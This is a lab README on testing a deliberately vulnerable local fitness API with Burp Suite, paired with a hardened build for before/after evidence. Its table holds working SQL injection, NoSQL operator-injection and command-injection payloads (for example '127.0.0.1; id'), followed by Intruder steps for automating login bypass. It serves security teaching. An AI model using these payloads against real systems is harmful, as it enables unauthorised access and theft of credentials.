# Testing the FitTrack API with Burp Suite

The brief asks for Burp **Repeater** and **Intruder**. The Python scripts in
`scripts/` automate the same requests, but here is how to reproduce every
finding by hand in Burp.

## Setup

1. Start the lab API: `python app/app.py` (listens on `127.0.0.1:5000`).
2. Point Burp's proxy at the traffic, or just use Repeater directly since
   the target is local.
3. Payload lists for Intruder are in `payloads/`:
   - `payloads/sqli.txt`
   - `payloads/nosqli.json`
   - `payloads/cmdi.txt`

## Repeater — confirm each flaw

| Finding | Request to send in Repeater |
|---------|------------------------------|
| SQLi auth bypass | `POST /api/v1/login` body `{"username":"admin'--","password":"x"}` |
| SQLi UNION dump | `GET /api/v1/workouts/search?activity=running' UNION SELECT id,username,password,email FROM users--` (URL-encode) |
| SQLi error oracle | `GET /api/v1/workouts/search?activity=running'` |
| NoSQLi bypass | `POST /api/v1/profile/login` body `{"username":"admin","pin":{"$ne":""}}` |
| NoSQLi dump | `POST /api/v1/profile/search` body `{"filter":{"username":{"$ne":""}}}` |
| CMDi | `POST /api/v1/devices/ping` body `{"host":"127.0.0.1; id"}` |

Watch the response: a `200` with a token, leaked rows, an `api_key`, or
`uid=0(root)` confirms the vulnerability.

## Intruder — automate payload testing

1. Send `POST /api/v1/login` to Intruder.
2. Mark the `username` value as the payload position (`§admin§`).
3. **Attack type:** Sniper.
4. **Payloads:** load `payloads/sqli.txt`.
5. Start the attack and sort by response length / status — bypass payloads
   return `200` and a longer body (contains `token`) while failures return
   `401`.

For the blind boolean test (`GET /api/v1/workouts/<id>`) use the status code
column: `200` = condition true, `404` = condition false.

For NoSQLi, use Intruder's **Pitchfork** or craft bodies from
`payloads/nosqli.json`; the operator objects (`{"$ne":""}`, `{"$regex":"^9"}`)
are the payloads.

## Comparing against the hardened build

Repeat any of the above against the matching `/api/v2/...` path. Every
injection payload returns `400 Bad Request` instead of succeeding — this is
the before/after evidence for the report.
